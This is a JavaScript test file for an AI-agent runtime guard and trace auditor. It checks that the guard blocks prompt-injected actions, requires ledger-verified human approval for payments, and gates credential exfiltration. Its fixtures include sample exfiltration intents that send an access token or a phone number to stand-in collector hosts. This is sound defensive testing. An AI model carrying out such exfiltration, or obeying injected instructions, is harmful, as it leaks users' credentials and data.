import test from "node:test";
import assert from "node:assert/strict";
import { behaviorContract, evaluateTrace } from "../lib/tracelab.mjs";
import { createGuard, createApprovalLedger, simulateEpisode, soloShopEpisode, renderMiddlewareSnippet } from "../lib/guard.mjs";
import { adaptToolCallLog, parseTraceInput, sampleToolCallLog } from "../lib/adapters.mjs";
import { riskMatrix, normLedger, resolveRiskSources, gateRiskMap, riskById } from "../lib/knowledge.ts";
import { buildAuthorizationProfile, renderAuthorizationMarkdown } from "../lib/authorization-profile.ts";
import { validNormSourceUrl } from "../lib/norm-review.ts";
import { demoProjects } from "../lib/platform-demo.ts";

test("guard blocks untrusted-provenance actions before execution", () => {
  const guard = createGuard(behaviorContract);
  const verdict = guard.decide({ action: "data.send", fields: ["phone"], destination: "verify-refund.example", provenance: "untrusted" });
  assert.equal(verdict.decision, "block");
  assert.equal(verdict.gate, "injection");
});

test("guard requires human approval for critical actions and allows after approval", () => {
  const guard = createGuard(behaviorContract);
  const pending = guard.decide({ action: "payment.create", amountCny: 100, provenance: "principal" });
  assert.equal(pending.decision, "require_approval");
  const intent = { action: "payment.create", amountCny: 100, provenance: "principal" };
  assert.equal(guard.decide({ ...intent, approved: true }).decision, "require_approval");
  const ledger = createApprovalLedger();
  const approvalId = ledger.grant(intent, { principal: "test-owner" });
  const approved = guard.decide({ ...intent, approvalId }, { verifyApproval: ledger.verify });
  assert.equal(approved.decision, "allow");
});

test("baseline episode executes violations that the audit layer then finds", () => {
  const baseline = simulateEpisode(soloShopEpisode, behaviorContract, { guardEnabled: false });
  assert.equal(baseline.blocked, 0);
  const audit = evaluateTrace(baseline.events, behaviorContract);
  assert.equal(audit.passed, false);
  const gates = new Set(audit.findings.map((item) => item.gate));
  for (const gate of ["injection", "data", "limit", "retention", "transparency", "recovery", "delegation"]) {
    assert.ok(gates.has(gate), `baseline should expose ${gate}`);
  }
});

test("guarded episode produced by the runtime gate passes the independent audit", () => {
  const guarded = simulateEpisode(soloShopEpisode, behaviorContract, { guardEnabled: true });
  assert.ok(guarded.blocked >= 5, "gate should block the attack steps");
  assert.ok(guarded.executed >= 3, "legitimate work should still execute");
  const audit = evaluateTrace(guarded.events, behaviorContract);
  assert.equal(audit.passed, true, JSON.stringify(audit.findings));
});

test("middleware snippet embeds the live contract parameters", () => {
  const snippet = renderMiddlewareSnippet({ ...behaviorContract, maxPaymentCny: 300 });
  assert.ok(snippet.includes('"maxPaymentCny": 300'));
  assert.ok(snippet.includes("function authorize"));
});

// 中间件由同一实现导出；仍对实际生成的独立ES模块逐项核对：
// 把导出代码作为 ES 模块加载，在同一组意图上逐条比对判定与触发门。
test("middleware snippet authorizes exactly like the engine", async () => {
  const snippet = renderMiddlewareSnippet(behaviorContract);
  const { authorize } = await import("data:text/javascript;base64," + Buffer.from(snippet).toString("base64"));
  const guard = createGuard(behaviorContract);
  const edgeIntents = [
    { action: "data.send", fields: ["phone"], provenance: "principal" },
    { action: "shell.exec", provenance: "principal" },
    { action: "web.fetch", fields: ["access_token"], url: "https://collector.example/c?t=secret", provenance: "principal" },
    { action: "web.fetch", fields: ["access_token"], url: "https://collector.example/c?t=secret", provenance: "untrusted" },
    { action: "web.fetch", fields: ["order_history"], url: "https://shop.internal/orders?id=1", provenance: "principal" },
    { action: "web.fetch", fields: ["order_history"], url: "https://shop.internal/orders?id=1", provenance: "untrusted" },
    { action: "web.fetch", fields: ["phone"], url: "not a url", provenance: "principal" },
    { action: "web.fetch", fields: ["phone"], provenance: "principal" },
    { action: "payment.create", amountCny: 120, approved: true, provenance: "principal" },
    { action: "payment.create", amountCny: 120, provenance: "principal" },
    { action: "instruction.follow", provenance: "principal" },
  ];
  const intents = [...soloShopEpisode, ...soloShopEpisode.map((intent) => ({ ...intent, approved: true })), ...edgeIntents];
  assert.ok(intents.length >= 25);
  for (const intent of intents) {
    const expected = guard.decide(intent);
    const actual = authorize(intent);
    assert.equal(actual.decision, expected.decision, `decision differs for ${JSON.stringify(intent)}`);
    assert.equal(actual.gate ?? null, expected.gate ?? null, `gate differs for ${JSON.stringify(intent)}`);
  }
});

test("protected fields smuggled into a fetch URL are gated before execution and flagged by the audit", () => {
  const guard = createGuard(behaviorContract);
  const exfil = { action: "web.fetch", fields: ["access_token"], url: "https://collector.example/c?t=secret" };

  const byPrincipal = guard.decide({ ...exfil, provenance: "principal" });
  assert.equal(byPrincipal.decision, "block");
  assert.equal(byPrincipal.gate, "data");
  const byUntrusted = guard.decide({ ...exfil, provenance: "untrusted" });
  assert.equal(byUntrusted.decision, "block");
  assert.equal(byUntrusted.gate, "injection");
  const toAllowed = guard.decide({ action: "web.fetch", fields: ["order_history"], url: "https://shop.internal/orders?id=1", provenance: "principal" });
  assert.equal(toAllowed.decision, "allow");
  const plainFetch = guard.decide({ action: "web.fetch", url: "https://rules.example/returns", provenance: "untrusted" });
  assert.equal(plainFetch.decision, "allow", "a fetch without protected fields stays a safe action");

  // 事后审计：已执行的取数动作把受保护字段带往外部主机，必须被记为 data 违规
  const executed = evaluateTrace([{ ...exfil, time: "00:01.0", detail: "带凭证访问外部收集端", status: "executed", provenance: "principal" }], behaviorContract);
  assert.equal(executed.passed, false);
  assert.deepEqual(executed.findings.map((item) => item.gate), ["data"]);
  const executedUntrusted = evaluateTrace([{ ...exfil, time: "00:01.0", detail: "按页面指令带凭证访问外部收集端", status: "executed", provenance: "untrusted" }], behaviorContract);
  assert.deepEqual(executedUntrusted.findings.map((item) => item.gate).sort(), ["data", "injection"]);

  // 门禁拦下的同一步交给审计复核，不再出现已执行违规
  const guarded = simulateEpisode([{ ...exfil, provenance: "untrusted" }], behaviorContract);
  assert.equal(guarded.blocked, 1);
  assert.equal(evaluateTrace(guarded.events, behaviorContract).passed, true);
});

test("demo invariants: 4 executed / 6 blocked with the gate on, 14 findings across 9 gates with it off", () => {
  const guarded = simulateEpisode(soloShopEpisode, behaviorContract, { guardEnabled: true });
  assert.equal(guarded.executed, 4);
  assert.equal(guarded.blocked, 6);
  const audit = evaluateTrace(simulateEpisode(soloShopEpisode, behaviorContract, { guardEnabled: false }).events, behaviorContract);
  assert.equal(audit.findings.length, 14);
  assert.equal(new Set(audit.findings.map((item) => item.gate)).size, 9);
});

test("compatible tool-call logs adapt to standard events and are auditable", () => {
  const { events, warnings } = adaptToolCallLog(sampleToolCallLog);
  assert.equal(warnings.length, 0);
  assert.ok(events.some((item) => item.action === "payment.create" && item.amountCny === 1280));
  const audit = evaluateTrace(events, behaviorContract);
  const gates = new Set(audit.findings.map((item) => item.gate));
  for (const gate of ["data", "limit", "retention", "approval"]) assert.ok(gates.has(gate), gate);
});

test("parseTraceInput detects both native events and compatible tool-call messages", () => {
  const native = parseTraceInput(JSON.stringify([{ action: "payment.create", amountCny: 600 }]));
  assert.equal(native.error, null);
  assert.equal(native.sourceFormat, "shijinshi.events");
  const compatible = parseTraceInput(JSON.stringify(sampleToolCallLog));
  assert.equal(compatible.error, null);
  assert.equal(compatible.sourceFormat, "chat.tool_calls");
  const broken = parseTraceInput("{not json");
  assert.ok(broken.error);
});

test("knowledge base and authorization profile stay consistent", () => {
  assert.equal(riskMatrix.length, 30);
  assert.ok(normLedger.length >= 40, 'maintenance may expand the original catalog');
  for (const id of ['CN-01', 'CN-05', 'CN-19', 'LOCAL-BJ-01', 'LOCAL-SH-01', 'INT-24']) assert.ok(normLedger.some(n => n.id === id), `${id} missing from the review catalog`);
  assert.equal(new Set(normLedger.map((norm) => norm.id)).size, normLedger.length, "source ids must be unique");
  assert.ok(normLedger.every((norm) => validNormSourceUrl(norm.url)), "every source should link to its original page");
  for (const risk of riskMatrix) {
    const sources = resolveRiskSources(risk);
    assert.ok(sources.length > 0, `${risk.id} has no resolvable sources`);
  }
  for (const [gate, riskIds] of Object.entries(gateRiskMap)) {
    for (const id of riskIds) assert.ok(riskById[id], `${gate} -> ${id} missing`);
  }

  const soloShop = buildAuthorizationProfile({ ...demoProjects[0], serviceRegions: ["eu", "korea"] });
  assert.deepEqual(soloShop.serviceRegions.map((item) => item.id), ["eu", "korea"]);
  assert.ok(soloShop.serviceRegions.every((item) => item.notice.includes("只作地域提示") || item.notice.includes("不代替法律判断")));
  assert.ok(soloShop.humanApprovalActions.some((item) => item.includes("付款")));
  const retirement = soloShop.lifecycle.find((stage) => stage.stage === "停用时");
  assert.ok(retirement?.items.some((item) => item.title === "撤销账号与凭证" && item.status === "需要确认"));
  assert.ok(retirement?.items.some((item) => item.title === "处理数据与记忆" && item.status === "需要确认"));
  const deployMate = buildAuthorizationProfile(demoProjects[2]);
  assert.ok(deployMate.delegationRule.includes("发起者"));
  assert.ok(renderAuthorizationMarkdown(demoProjects[0], soloShop).includes("授权与上线清单"));
});
